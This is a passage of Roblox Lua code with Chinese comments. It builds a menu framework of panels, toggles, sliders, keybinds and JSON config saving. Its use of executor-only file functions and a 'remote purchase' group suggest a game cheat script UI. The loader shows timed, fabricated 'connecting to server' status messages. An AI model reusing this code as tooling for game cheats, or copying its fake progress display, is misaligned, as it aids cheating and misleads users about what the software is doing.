		setSurfaceAlphaInstant(1)   -- 回到静止状态，下次打开不会残留半透明
	end)
	morph:Play()

	tweenRadius(PANEL_RADIUS_PILL, PANEL_CLOSE_TIME, Enum.EasingStyle.Quint, Enum.EasingDirection.In)

	trackTween(TweenService:Create(
		panelSurface,
		TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
		{ Position = UDim2.new(0, 0, 0, 8) }
	)):Play()

	fadeSurface(0, 0.16, 0)
	trackTween(TweenService:Create(
		panelStroke,
		TweenInfo.new(0.16, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
		{ Transparency = 1 }
	)):Play()
	fadeIsland(1, 0.20, 0.10)
end

local function togglePanel()
	if state.panelOpen then closePanel() else openPanel() end
end

local function destroyAll()
	pcall(function() gui:Destroy() end)
end

-- 胶囊点击：展开/收起面板
local holdTimer = nil
local function hitIsland(input)
	local p = input.Position
	local a = island.AbsolutePosition
	local s = island.AbsoluteSize
	return p.X >= a.X - 8 and p.X <= a.X + s.X + 8
		and p.Y >= a.Y - 8 and p.Y <= a.Y + s.Y + 8
end

UserInputService.InputBegan:Connect(function(input, processed)
	if processed then return end
	if input.UserInputType ~= Enum.UserInputType.MouseButton1
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if not hitIsland(input) then return end
	state.pressing = true
	holdTimer = task.delay(0.55, function()
		state.pressing = false
		openPanel()
	end)
end)

UserInputService.InputEnded:Connect(function(input)
	if input.UserInputType ~= Enum.UserInputType.MouseButton1
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if holdTimer then
		pcall(task.cancel, holdTimer)
		holdTimer = nil
	end
	if state.pressing then
		togglePanel()
	end
	state.pressing = false
end)

-- 拖动标题栏移动面板
do
	local dragging = false
	local startPos, startMouse
	panelHeader.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1
			or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			startPos = panel.Position
			startMouse = input.Position
			local moveConn, endConn
			moveConn = UserInputService.InputChanged:Connect(function(mv)
				if not dragging then return end
				if mv.UserInputType ~= Enum.UserInputType.MouseMovement
					and mv.UserInputType ~= Enum.UserInputType.Touch then return end
				local delta = mv.Position - startMouse
				panel.Position = UDim2.new(
					startPos.X.Scale, startPos.X.Offset + delta.X,
					startPos.Y.Scale, startPos.Y.Offset + delta.Y
				)
			end)
			endConn = UserInputService.InputEnded:Connect(function()
				if not dragging then return end
				dragging = false
				panelMoved = true
				pcall(function() moveConn:Disconnect() end)
				pcall(function() endConn:Disconnect() end)
			end)
		end
	end)
end

--==================== 加载动画 ====================
local function stopLoadHeartbeat()
	if state.loadHeartbeat then
		pcall(function() state.loadHeartbeat:Disconnect() end)
		state.loadHeartbeat = nil
	end
end

local function setLoaderProgress(ratio, status, footer)
	ratio = math.clamp(ratio or 0, 0, 1)
	loaderFill.Size = UDim2.new(ratio, 0, 1, 0)
	loaderPercent.Text = ("%d%%"):format(math.floor(ratio * 100))
	if status then loaderStatus.Text = tostring(status) end
	if footer then loaderFooter.Text = tostring(footer) end
end

local function openLoader()
	island.Visible = false
	panel.Visible = false
	state.progressReady = false
	state.featuresReady = false
	state.loaderClosing = false
	loader.Visible = true
	loader.Size = UDim2.new(0, S.LoaderW * 0.7, 0, S.LoaderH * 0.7)
	loader.BackgroundTransparency = 1
	TweenService:Create(
		loader,
		TweenInfo.new(0.38, Enum.EasingStyle.Back, Enum.EasingDirection.Out, 0, false, 0.12),
		{ Size = UDim2.new(0, S.LoaderW, 0, S.LoaderH), BackgroundTransparency = 0 }
	):Play()
	setLoaderProgress(0, "正在加载...", "等待服务端响应")
end

local tryFinishLoader

local function closeLoader()
	if state.loaderClosing then return end
	state.loaderClosing = true
	state.loading = false
	stopLoadHeartbeat()
	local exit = TweenService:Create(loader, TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
		Size = UDim2.new(0, S.LoaderW * 0.86, 0, S.LoaderH * 0.86),
		BackgroundTransparency = 1,
	})
	exit.Completed:Connect(function()
		loader.Visible = false
		island.Visible = true
	end)
	exit:Play()
end

function tryFinishLoader()
	if state.loaderClosing then return end
	if state.progressReady and state.featuresReady then
		closeLoader()
	end
end

local LOAD_STATUSES = {
	"正在初始化...",
	"正在拉取资源...",
	"正在校验模块...",
	"正在连接服务端...",
	"正在准备面板...",
}

local function startAutoLoad(duration)
	duration = duration or 3.2
	state.loading = true
	state.overloadToken = state.overloadToken + 1
	local token = state.overloadToken
	local start = os.clock()
	local shineClock = 0

	local heartbeat
	heartbeat = RunService.Heartbeat:Connect(function(dt)
		if token ~= state.overloadToken or not state.loading then return end
		local progress = math.clamp((os.clock() - start) / duration, 0, 1)
		local status = LOAD_STATUSES[math.ceil(progress * #LOAD_STATUSES)] or "正在加载..."
		setLoaderProgress(progress, status, "连接已建立")

		shineClock = shineClock + (dt or 0.03)
		local span = loaderTrack.AbsoluteSize.X
		local x = -90 + ((shineClock * 120) % (span + 180))
		loaderShine.Position = UDim2.new(0, x, 0.5, 0)

		if progress >= 1 then
			pcall(function() heartbeat:Disconnect() end)
			state.loadHeartbeat = nil
			state.progressReady = true
			setLoaderProgress(1, "加载完成", "等待功能就绪")
			task.delay(0.25, tryFinishLoader)
		end
	end)
	state.loadHeartbeat = heartbeat
end

--==================== 页面 / 控件 ====================
local groups = {}
local pages = {}
local pageIndex = {}
local currentPage = nil
local selectPage
local API = {}

local NAV_W = 132
local ROW_GAP = 6

local function newGroup(title)
	local g = { title = title, pages = {} }
	table.insert(groups, g)
	return g
end

local function makeNavButton(text, y, indent, isGroupHeader)
	local btn = Instance.new("TextButton")
	btn.Name = "Nav_" .. tostring(text)
	btn.BackgroundColor3 = isGroupHeader and Color3.fromRGB(0, 0, 0) or Color3.fromRGB(12, 13, 18)
	btn.BackgroundTransparency = isGroupHeader and 1 or 0.45
	btn.BorderSizePixel = 0
	btn.AutoButtonColor = false
	btn.Position = UDim2.new(0, 4, 0, y)
	btn.Size = UDim2.new(1, -8, 0, isGroupHeader and 24 or 36)
	btn.Text = ""
	btn.ZIndex = 6
	btn.Parent = nav
	roundCorner(btn, isGroupHeader and 4 or 9)

	local l = label(btn, {
		text = text,
		font = isGroupHeader and Enum.Font.GothamBold or Enum.Font.GothamSemibold,
		textSize = isGroupHeader and 12 or 14,
		color = isGroupHeader and S.TextSecondary or S.TextPrimary,
		size = UDim2.new(1, -16, 1, 0),
		pos = UDim2.new(0, indent, 0, 0),
	})
	return btn, l
end

rebuildNav = function()
	do
		local kids = nav:GetChildren()
		for i = #kids, 1, -1 do
			local c = kids[i]
			if c:IsA("TextButton") then
				pcall(function() c:Destroy() end)
			end
		end
	end
	local y = 8
	for _, g in ipairs(groups) do
		local btn, lb = makeNavButton(g.title, y, 14, false)
		g.navButton = btn
		g.navLabel = lb
		btn.MouseButton1Click:Connect(function()
			local target = g.lastPage or g.pages[1]
			if target then selectPage(target) end
		end)
		y = y + 36
	end
	nav.CanvasSize = UDim2.new(0, 0, 0, y + 6)
	navDirty = false
	if paintNav then paintNav() end
end

renderChips = function(group)
	do
		local kids = chipsRow:GetChildren()
		for i = #kids, 1, -1 do
			local c = kids[i]
			if c:IsA("TextButton") then
				pcall(function() c:Destroy() end)
			end
		end
	end
	local x = 0
	for _, page in ipairs(group.pages) do
		local chip = Instance.new("TextButton")
		chip.Name = "Chip_" .. tostring(page.title)
		chip.BackgroundColor3 = Color3.fromRGB(12, 13, 18)
		chip.BackgroundTransparency = 0.45
		chip.BorderSizePixel = 0
		chip.AutoButtonColor = false
		chip.Position = UDim2.new(0, x, 0, 0)
		chip.Size = UDim2.new(0, 112, 0, 32)
		chip.Text = ""
		chip.ZIndex = 6
		chip.Parent = chipsRow
		roundCorner(chip, 9)
		local l = label(chip, {
			text = tostring(page.title),
			font = Enum.Font.GothamSemibold,
			textSize = 14,
			size = UDim2.new(1, -12, 1, 0),
			pos = UDim2.new(0, 6, 0, 0),
			align = Enum.TextXAlignment.Center,
		})
		page.chip = chip
		page.chipLabel = l
		chip.MouseButton1Click:Connect(function()
			selectPage(page)
		end)
		x = x + 116
	end
	chipsRow.CanvasSize = UDim2.new(0, x + 4, 0, 0)
end

local function newPage(group, title)
	local sc = Instance.new("ScrollingFrame")
	sc.Name = "Page_" .. tostring(title)
	sc.BackgroundTransparency = 1
	sc.BorderSizePixel = 0
	sc.Size = UDim2.new(1, 0, 1, 0)
	sc.Position = UDim2.new(0, 0, 0, 0)
	sc.CanvasSize = UDim2.new(0, 0, 0, 0)
	sc.ScrollBarThickness = 3
	sc.ScrollBarImageColor3 = S.Accent
	sc.ScrollBarImageTransparency = 0.4
	sc.ClipsDescendants = true
	sc.Visible = false
	sc.ZIndex = 5
	sc.Parent = pagesHost

	navDirty = true
	local page = { title = title, group = group, scroller = sc, y = 2 }
	table.insert(group.pages, page)
	table.insert(pages, page)
	pageIndex[title] = page
	return page
end

paintNav = function()
	for _, g in ipairs(groups) do
		local active = currentPage ~= nil and currentPage.group == g
		if g.navButton then
			g.navButton.BackgroundTransparency = active and 0.12 or 0.45
			g.navLabel.TextColor3 = active and S.TextPrimary or S.TextSecondary
		end
	end
end

selectPage = function(page)
	if type(page) == "number" then page = pages[page] end
	if not page then return end
	for _, p in ipairs(pages) do
		p.scroller.Visible = (p == page)
	end
	if page.group then page.group.lastPage = page end
	if currentPage == nil or currentPage.group ~= page.group then
		if renderChips and page.group then renderChips(page.group) end
	end
	currentPage = page
	if navDirty then rebuildNav() end
	paintNav()
	if currentPage.group then
		for _, p in ipairs(currentPage.group.pages) do
			if p.chip then
				p.chip.BackgroundTransparency = (p == currentPage) and 0.15 or 0.45
				p.chipLabel.TextColor3 = (p == currentPage) and S.TextPrimary or S.TextSecondary
			end
		end
	end
end

local function rowBase(page, height, clickable)
	local row
	if clickable == false then
		row = Instance.new("Frame")
	else
		row = Instance.new("TextButton")
		row.AutoButtonColor = false
		row.Text = ""
	end
	row.BackgroundColor3 = S.RowColor
	row.BackgroundTransparency = 0.35
	row.BorderSizePixel = 0
	row.Position = UDim2.new(0, 0, 0, page.y)
	row.Size = UDim2.new(1, -6, 0, height)
	row.ZIndex = 6
	row.Parent = page.scroller
	roundCorner(row, 10)

	page.y = page.y + height + ROW_GAP
	page.scroller.CanvasSize = UDim2.new(0, 0, 0, page.y + 8)
	return row
end

--== 页内元素 ==--
local function addSection(page, title)
	local holder = Instance.new("Frame")
	holder.BackgroundTransparency = 1
	holder.Position = UDim2.new(0, 0, 0, page.y)
	holder.Size = UDim2.new(1, -6, 0, 28)
	holder.ZIndex = 6
	holder.Parent = page.scroller

	local bar = Instance.new("Frame")
	bar.Size = UDim2.new(0, 3, 0, 16)
	bar.Position = UDim2.new(0, 2, 0.5, -6)
	bar.BackgroundColor3 = S.Accent
	bar.BorderSizePixel = 0
	bar.Parent = holder
	Instance.new("UICorner", bar).CornerRadius = UDim.new(1, 0)

	label(holder, {
		text = tostring(title or ""),
		font = Enum.Font.GothamBold,
		textSize = 14,
		color = S.TextSecondary,
		size = UDim2.new(1, -16, 1, 0),
		pos = UDim2.new(0, 12, 0, 0),
	})

	page.y = page.y + 28 + 4
	page.scroller.CanvasSize = UDim2.new(0, 0, 0, page.y + 8)
	return nil
end

local function addSpace(page, h)
	page.y = page.y + (h or 6)
	page.scroller.CanvasSize = UDim2.new(0, 0, 0, page.y + 8)
end

local function addParagraph(page, title, desc)
	local height = desc and #tostring(desc) > 0 and 66 or 40
	local row = rowBase(page, height, false)
	label(row, {
		text = tostring(title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 14,
		size = UDim2.new(1, -24, 0, 18),
		pos = UDim2.new(0, 12, 0, 7),
	})
	if desc then
		label(row, {
			text = tostring(desc),
			font = Enum.Font.Gotham,
			textSize = 13,
			color = S.TextSecondary,
			size = UDim2.new(1, -24, 0, 26),
			pos = UDim2.new(0, 12, 0, 24),
			wrap = true,
			valign = Enum.TextYAlignment.Top,
		})
	end
	return nil
end

local function addToggle(page, opts)
	opts = opts or {}
	local row = rowBase(page, 52)
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 15,
		size = UDim2.new(1, -96, 1, 0),
		pos = UDim2.new(0, 14, 0, 0),
		wrap = true,
	})

	local track = Instance.new("Frame")
	track.AnchorPoint = Vector2.new(1, 0.5)
	track.Position = UDim2.new(1, -14, 0.5, 0)
	track.Size = UDim2.new(0, 48, 0, 27)
	track.BackgroundColor3 = Color3.fromRGB(62, 64, 72)
	track.BorderSizePixel = 0
	track.ZIndex = 7
	track.Parent = row
	Instance.new("UICorner", track).CornerRadius = UDim.new(1, 0)

	local knob = Instance.new("Frame")
	knob.AnchorPoint = Vector2.new(0, 0.5)
	knob.Position = UDim2.new(0, 3, 0.5, 0)
	knob.Size = UDim2.new(0, 21, 0, 21)
	knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	knob.BorderSizePixel = 0
	knob.ZIndex = 8
	knob.Parent = track
	Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

	local element = { kind = "toggle", Title = opts.title, Flag = opts.flag, Value = opts.value and true or false }

	local function render()
		track.BackgroundColor3 = element.Value and S.Accent or Color3.fromRGB(62, 64, 72)
		knob.Position = element.Value and UDim2.new(1, -27, 0.5, 0) or UDim2.new(0, 3, 0.5, 0)
	end

	function element:Set(v)
		element.Value = v and true or false
		render()
	end
	function element:Get() return element.Value end

	row.MouseButton1Click:Connect(function()
		element.Value = not element.Value
		render()
		if opts.callback then
			local ok, err = pcall(opts.callback, element.Value)
			if not ok then warn("[Island] toggle " .. tostring(opts.title) .. ": " .. tostring(err)) end
		end
	end)

	render()
	if opts.invokeOnCreate then
		pcall(opts.callback, element.Value)
	end
	return element
end

local function addSlider(page, opts)
	opts = opts or {}
	local row = rowBase(page, 64)
	row.BackgroundTransparency = 0.35

	local titleLabel = label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 14,
		size = UDim2.new(1, -100, 0, 18),
		pos = UDim2.new(0, 14, 0, 8),
	})

	local valueLabel = label(row, {
		text = "",
		font = Enum.Font.GothamBold,
		textSize = 14,
		color = S.Accent,
		align = Enum.TextXAlignment.Right,
		size = UDim2.new(0, 76, 0, 18),
		pos = UDim2.new(1, -84, 0, 8),
	})

	local track = Instance.new("Frame")
	track.Position = UDim2.new(0, 14, 0, 40)
	track.Size = UDim2.new(1, -28, 0, 10)
	track.BackgroundColor3 = Color3.fromRGB(48, 49, 60)
	track.BorderSizePixel = 0
	track.ClipsDescendants = true
	track.ZIndex = 7
	track.Parent = row
	Instance.new("UICorner", track).CornerRadius = UDim.new(1, 0)

	local fill = Instance.new("Frame")
	fill.Size = UDim2.new(0, 0, 1, 0)
	fill.BackgroundColor3 = S.Accent
	fill.BorderSizePixel = 0
	fill.ZIndex = 8
	fill.Parent = track
	Instance.new("UICorner", fill).CornerRadius = UDim.new(1, 0)

	local minValue = tonumber(opts.min) or 0
	local maxValue = tonumber(opts.max) or 100
	local step = tonumber(opts.step) or 0
	if maxValue <= minValue then maxValue = minValue + 1 end

	local element = { kind = "slider", Title = opts.title, Flag = opts.flag, Value = tonumber(opts.value) or minValue }

	local function paint()
		local ratio = 0
		if maxValue > minValue then
			ratio = (element.Value - minValue) / (maxValue - minValue)
		end
		ratio = math.clamp(ratio, 0, 1)
		fill.Size = UDim2.new(ratio, 0, 1, 0)
		local shown = element.Value
		if step >= 1 then
			valueLabel.Text = ("%d"):format(math.floor(shown + 0.5))
		else
			valueLabel.Text = ("%.2f"):format(shown)
		end
	end

	local function apply(raw, fire)
		raw = math.clamp(tonumber(raw) or minValue, minValue, maxValue)
		if step > 0 then
			raw = minValue + math.floor((raw - minValue) / step + 0.5) * step
		end
		element.Value = math.clamp(raw, minValue, maxValue)
		paint()
		if fire and opts.callback then
			local ok, err = pcall(opts.callback, element.Value)
			if not ok then warn("[Island] slider " .. tostring(opts.title) .. ": " .. tostring(err)) end
		end
	end

	function element:Set(v, fire)
		apply(v, fire == true)
	end
	function element:Get() return element.Value end

	local dragging = false
	local function pickFromX(x)
		local abs = track.AbsolutePosition.X
		local width = math.max(track.AbsoluteSize.X, 1)
		apply(minValue + (maxValue - minValue) * math.clamp((x - abs) / width, 0, 1), true)
	end

	row.MouseButton1Down:Connect(function()
		dragging = true
	end)
	row.MouseButton1Click:Connect(function()
		local p = UserInputService:GetMouseLocation()
		if p then pickFromX(p.X) end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if not dragging then return end
		if input.UserInputType == Enum.UserInputType.MouseMovement
			or input.UserInputType == Enum.UserInputType.Touch then
			pickFromX(input.Position.X)
		end
	end)
	UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1
			or input.UserInputType == Enum.UserInputType.Touch then
			dragging = false
		end
	end)

	paint()
	return element
end

local function addDropdown(page, opts)
	opts = opts or {}
	local row = rowBase(page, 52)
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 15,
		size = UDim2.new(0.5, -18, 1, 0),
		pos = UDim2.new(0, 14, 0, 0),
		wrap = true,
	})

	local valueLabel = label(row, {
		text = "",
		font = Enum.Font.GothamMedium,
		textSize = 14,
		color = S.Accent,
		align = Enum.TextXAlignment.Right,
		size = UDim2.new(0.5, -28, 1, 0),
		pos = UDim2.new(0.5, 0, 0, 0),
	})

	local chevron = label(row, {
		text = "›",
		font = Enum.Font.GothamBold,
		textSize = 16,
		color = S.TextSecondary,
		align = Enum.TextXAlignment.Right,
		size = UDim2.new(0, 14, 1, 0),
		pos = UDim2.new(1, -16, 0, 0),
	})

	local list = {}
	local rawList = opts.values
	if type(rawList) == "table" then
		for _, v in ipairs(rawList) do
			if type(v) == "table" then
				table.insert(list, tostring(v.Title or v.title or v.text or ""))
			else
				table.insert(list, tostring(v))
			end
		end
	end
	if #list == 0 then table.insert(list, tostring(opts.value or "无")) end

	local element = { kind = "dropdown", Title = opts.title, Flag = opts.flag, Values = list }
	element.Value = opts.value ~= nil and tostring(opts.value) or list[1]

	local function paint()
		valueLabel.Text = tostring(element.Value)
	end

	local function indexOf(v)
		for i, item in ipairs(element.Values) do
			if item == v then return i end
		end
		return nil
	end

	function element:Set(v)
		element.Value = tostring(v)
		paint()
	end
	function element:Get() return element.Value end
	function element:Refresh(values)
		local newList = {}
		for _, v in ipairs(values or {}) do
			table.insert(newList, tostring(v))
		end
		if #newList == 0 then table.insert(newList, element.Value) end
		element.Values = newList
		if not indexOf(element.Value) then element.Value = newList[1] end
		paint()
	end

	row.MouseButton1Click:Connect(function()
		local idx = indexOf(element.Value) or 0
		local nextIdx = idx % #element.Values + 1
		element.Value = element.Values[nextIdx]
		paint()
		if opts.callback then pcall(opts.callback, element.Value) end
	end)

	paint()
	return element
end

local COLOR_LIST = {
	{ "红色", Color3.fromRGB(255, 0, 0) },
	{ "黄色", Color3.fromRGB(255, 255, 0) },
	{ "绿色", Color3.fromRGB(0, 255, 0) },
	{ "蓝色", Color3.fromRGB(0, 150, 255) },
	{ "紫色", Color3.fromRGB(150, 0, 255) },
	{ "白色", Color3.fromRGB(255, 255, 255) },
	{ "黑色", Color3.fromRGB(0, 0, 0) },
	{ "青色", Color3.fromRGB(0, 255, 255) },
	{ "橙色", Color3.fromRGB(255, 165, 0) },
	{ "粉色", Color3.fromRGB(255, 105, 180) },
}

local function addColorpicker(page, opts)
	opts = opts or {}
	local row = rowBase(page, 52)
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 15,
		size = UDim2.new(1, -108, 1, 0),
		pos = UDim2.new(0, 14, 0, 0),
	})

	local swatch = Instance.new("Frame")
	swatch.AnchorPoint = Vector2.new(1, 0.5)
	swatch.Position = UDim2.new(1, -14, 0.5, 0)
	swatch.Size = UDim2.new(0, 36, 0, 26)
	swatch.BackgroundColor3 = opts.default or Color3.fromRGB(255, 0, 0)
	swatch.BorderSizePixel = 0
	swatch.ZIndex = 7
	swatch.Parent = row
	roundCorner(swatch, 7)

	local element = { kind = "colorpicker", Title = opts.title, Flag = opts.flag, Value = swatch.BackgroundColor3 }
	local index = 1

	function element:Get() return element.Value end
	function element:Set(c)
		element.Value = c
		swatch.BackgroundColor3 = c
		for i, item in ipairs(COLOR_LIST) do
			if item[2] == c then index = i break end
		end
	end

	row.MouseButton1Click:Connect(function()
		index = index % #COLOR_LIST + 1
		local item = COLOR_LIST[index]
		element.Value = item[2]
		swatch.BackgroundColor3 = item[2]
		if opts.callback then pcall(opts.callback, item[2]) end
	end)

	return element
end

local function addButton(page, opts)
	opts = opts or {}
	local row = rowBase(page, 46)
	local textColor = opts.color or S.TextPrimary
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 15,
		color = textColor,
		align = Enum.TextXAlignment.Center,
		size = UDim2.new(1, -20, 1, 0),
		pos = UDim2.new(0, 10, 0, 0),
		wrap = true,
	})
	local element = { kind = "button", Title = opts.title, Flag = opts.flag }
	function element:Press() end
	row.MouseButton1Click:Connect(function()
		if opts.callback then
			local ok, err = pcall(opts.callback)
			if not ok then warn("[Island] button " .. tostring(opts.title) .. ": " .. tostring(err)) end
		end
	end)
	return element
end

local function addInput(page, opts)
	opts = opts or {}
	local row = rowBase(page, 54)
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 14,
		size = UDim2.new(0.42, -14, 1, 0),
		pos = UDim2.new(0, 14, 0, 0),
	})

	local box = Instance.new("TextBox")
	box.AnchorPoint = Vector2.new(1, 0.5)
	box.Position = UDim2.new(1, -12, 0.5, 0)
	box.Size = UDim2.new(0.55, 0, 0, 32)
	box.BackgroundColor3 = Color3.fromRGB(30, 31, 40)
	box.BackgroundTransparency = 0.1
	box.BorderSizePixel = 0
	box.ClearTextOnFocus = false
	box.Font = Enum.Font.GothamMedium
	box.TextSize = 14
	box.TextColor3 = S.TextPrimary
	box.PlaceholderText = opts.placeholder or ""
	box.Text = tostring(opts.value or "")
	box.ZIndex = 7
	box.Parent = row
	roundCorner(box, 8)

	local element = { kind = "input", Title = opts.title, Flag = opts.flag, Value = box.Text }
	function element:Get() return box.Text end
	function element:Set(v)
		box.Text = tostring(v)
		element.Value = box.Text
	end

	box.FocusLost:Connect(function()
		element.Value = box.Text
		if opts.callback then pcall(opts.callback, box.Text) end
	end)

	return element
end

local function addKeybind(page, opts)
	opts = opts or {}
	local row = rowBase(page, 50)
	label(row, {
		text = tostring(opts.title or ""),
		font = Enum.Font.GothamSemibold,
		textSize = 15,
		size = UDim2.new(1, -118, 1, 0),
		pos = UDim2.new(0, 14, 0, 0),
	})

	local chip = Instance.new("TextLabel")
	chip.AnchorPoint = Vector2.new(1, 0.5)
	chip.Position = UDim2.new(1, -14, 0.5, 0)
	chip.Size = UDim2.new(0, 82, 0, 28)
	chip.BackgroundColor3 = Color3.fromRGB(30, 31, 40)
	chip.BorderSizePixel = 0
	chip.Font = Enum.Font.GothamBold
	chip.TextSize = 12
	chip.TextColor3 = S.Accent
	chip.Text = opts.value and tostring(opts.value.Name or opts.value) or "未绑定"
	chip.ZIndex = 7
	chip.Parent = row
	roundCorner(chip, 7)

	local element = { kind = "keybind", Title = opts.title, Flag = opts.flag, Value = chip.Text, Binding = nil }
	local capturing = false

	local function bind(codeName)
		element.Binding = codeName
		chip.Text = codeName
		if opts.callback then pcall(opts.callback, codeName) end
	end

	function element:Set(v)
		element.Binding = tostring(v)
		chip.Text = tostring(v)
	end

	row.MouseButton1Click:Connect(function()
		capturing = true
		chip.Text = "按一个键..."
	end)

	UserInputService.InputBegan:Connect(function(input)
		if capturing then
			if input.UserInputType == Enum.UserInputType.Keyboard then
				capturing = false
				local code = input.KeyCode and (input.KeyCode.Name or tostring(input.KeyCode)) or "Unknown"
				bind(code)
			end
			return
		end
		if element.Binding and input.UserInputType == Enum.UserInputType.Keyboard then
			local code = input.KeyCode and (input.KeyCode.Name or tostring(input.KeyCode)) or nil
			if code and code == element.Binding then
				if opts.callback then pcall(opts.callback, code) end
			end
		end
	end)

	return element
end

--==================== WindUI 兼容层 ====================
local flagRegistry = {}

local function registerFlag(flag, element)
	if type(flag) ~= "string" or flag == "" then return end
	flagRegistry[flag] = element
end

local function colorToText(c)
	local ok, r, g, b = pcall(function()
		return math.floor(c.R * 255 + 0.5), math.floor(c.G * 255 + 0.5), math.floor(c.B * 255 + 0.5)
	end)
	if ok and r then return ("%d,%d,%d"):format(r, g, b) end
	return nil
end

local function collectState()
	local out = {}
	for flag, element in pairs(flagRegistry) do
		local v = element.Value
		if v ~= nil then
			if typeof(v) == "Color3" then
				out[flag] = colorToText(v) or "255,0,0"
			elseif type(v) == "string" or type(v) == "number" or type(v) == "boolean" then
				out[flag] = v
			end
		end
	end
	return out
end

local function applyState(stateTable)
	if type(stateTable) ~= "table" then return end
	for flag, value in pairs(stateTable) do
		local element = flagRegistry[flag]
		if element and element.Set then
			if element.kind == "colorpicker" and type(value) == "string" then
				local r, g, b = value:match("^(%d+),(%d+),(%d+)$")
				if r then
					pcall(function() element:Set(Color3.fromRGB(tonumber(r), tonumber(g), tonumber(b))) end)
				end
			else
				pcall(function() element:Set(value) end)
			end
		end
	end
end

local ConfigManager = {}
function ConfigManager:AllConfigs()
	local list = {}
	local ok = pcall(function()
		if listfiles and isfolder and isfolder("BCNK/configs") then
			for _, path in ipairs(listfiles("BCNK/configs")) do
				local name = tostring(path):match("([^/\\]+)%.json$")
				if name then table.insert(list, name) end
			end
		end
	end)
	if not ok or #list == 0 then list = { "default" } end
	return list
end

function ConfigManager:Config(name)
	name = tostring(name or "default")
	local cfg = {}
	function cfg:Save()
		local payload = collectState()
		local ok = pcall(function()
			if not writefile then return false end
			if makefolder and isfolder and not isfolder("BCNK/configs") then
				makefolder("BCNK")
				makefolder("BCNK/configs")
			end
			local json = game:GetService("HttpService"):JSONEncode(payload)
			writefile("BCNK/configs/" .. name .. ".json", json)
		end)
		ConfigManager.last = payload
		return ok
	end
	function cfg:Load()
		local loaded = nil
		pcall(function()
			if readfile and isfile and isfile("BCNK/configs/" .. name .. ".json") then
				local body = readfile("BCNK/configs/" .. name .. ".json")
				loaded = game:GetService("HttpService"):JSONDecode(body)
			end
		end)
		if not loaded and tostring(name) == "default" then
			loaded = ConfigManager.last
		end
		if loaded then
			applyState(loaded)
			return true
		end
		return false
	end
	return cfg
end

function ConfigManager:CreateConfig(name)
	return self:Config(name)
end

local function makePageMethods(tab)
	function tab:Section(cfg)
		addSection(tab._page, cfg and cfg.Title or "")
		return tab
	end
	function tab:Paragraph(cfg)
		cfg = cfg or {}
		addParagraph(tab._page, cfg.Title or "", cfg.Desc)
		return tab
	end
	function tab:Space()
		addSpace(tab._page, 6)
		return tab
	end
	function tab:Toggle(cfg)
		cfg = cfg or {}
		local el = addToggle(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			value = cfg.Default == true,
			callback = cfg.Callback,
			invokeOnCreate = cfg.Default == true,
		})
		registerFlag(cfg.Flag, el)
		return el
	end
	function tab:Slider(cfg)
		cfg = cfg or {}
		local v = cfg.Value
		local minV, maxV, defV
		if type(v) == "table" then
			minV, maxV, defV = v.Min, v.Max, v.Default
		else
			minV, maxV, defV = cfg.Min, cfg.Max, cfg.Default
		end
		local el = addSlider(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			min = minV,
			max = maxV,
			step = cfg.Step,
			value = defV,
			callback = cfg.Callback,
		})
		registerFlag(cfg.Flag, el)
		return el
	end
	function tab:Dropdown(cfg)
		cfg = cfg or {}
		local el = addDropdown(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			values = cfg.Values or cfg.Options,
			value = cfg.Value,
			callback = cfg.Callback,
		})
		registerFlag(cfg.Flag, el)
		return el
	end
	function tab:Colorpicker(cfg)
		cfg = cfg or {}
		local el = addColorpicker(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			default = cfg.Default,
			callback = cfg.Callback,
		})
		registerFlag(cfg.Flag, el)
		return el
	end
	function tab:Button(cfg)
		cfg = cfg or {}
		return addButton(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			color = cfg.Color,
			callback = cfg.Callback,
		})
	end
	function tab:Input(cfg)
		cfg = cfg or {}
		local el = addInput(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			value = cfg.Value,
			placeholder = cfg.Placeholder,
			callback = cfg.Callback,
		})
		registerFlag(cfg.Flag, el)
		return el
	end
	function tab:Keybind(cfg)
		cfg = cfg or {}
		local el = addKeybind(tab._page, {
			title = cfg.Title,
			flag = cfg.Flag,
			value = cfg.Value,
			callback = cfg.Callback,
		})
		return el
	end
	function tab:Label(cfg)
		cfg = cfg or {}
		addParagraph(tab._page, cfg.Title or cfg.Text or "", cfg.Desc)
		return tab
	end
	function tab:Select()
		selectPage(tab._page)
	end
	tab.Options = {}
	return tab
end

local function makeSection(groupTitle)
	local g = newGroup(groupTitle)
	local obj = { _group = g, Title = groupTitle }
	function obj:Tab(cfg)
		cfg = cfg or {}
		local page = newPage(g, tostring(cfg.Title or "页面"))
		local tab = { _page = page, _group = g, Title = cfg.Title }
		return makePageMethods(tab)
	end
	function obj:Tag() return obj end
	function obj:Space() return obj end
	return obj
end

local windowObject

local function makeWindow(cfg)
	cfg = cfg or {}
	local win = {
		Title = cfg.Title or "BCNK",
		ConfigManager = ConfigManager,
		CurrentConfig = ConfigManager:Config("default"),
		UIElements = nil,
	}
	function win:Section(c)
		c = c or {}
		return makeSection(tostring(c.Title or "分组"))
	end
	function win:Tab(c)
		c = c or {}
		local g = newGroup("远程购买")
